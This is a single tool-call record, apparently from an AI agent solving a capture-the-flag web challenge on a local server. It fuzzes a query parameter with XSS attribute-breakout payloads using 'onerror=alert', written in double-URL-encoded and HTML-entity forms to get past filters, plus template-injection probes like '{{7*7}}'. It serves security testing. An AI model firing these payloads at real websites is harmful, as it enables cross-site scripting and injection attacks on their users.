# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对比双重URL编码、十六进制/命名实体与模板表达式，判断服务端是否二次解码或存在模板渲染差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-body-size":1200,"max-requests":10,"query":{"name":"{{params(p)}}"},"regexp-match":"49|flag|Congratulations|Sorry","timeout":10,"url":"http://127.0.0.1:33076/page","variables":{"p":["x\" onerror=alert%2528'XSS'%2529 x=\"","x\" onerror=alert\u0026#x28;'XSS'\u0026#x29; x=\"","x\" onerror=alert\u0026lpar;'XSS'\u0026rpar; x=\"","{{7*7}}","${7*7}","%s%s","{0}","x\" onerror=alert\u0026#40;'XSS'\u0026#41; x=\""]}},"identifier":"decode_and_template_probe"}
```

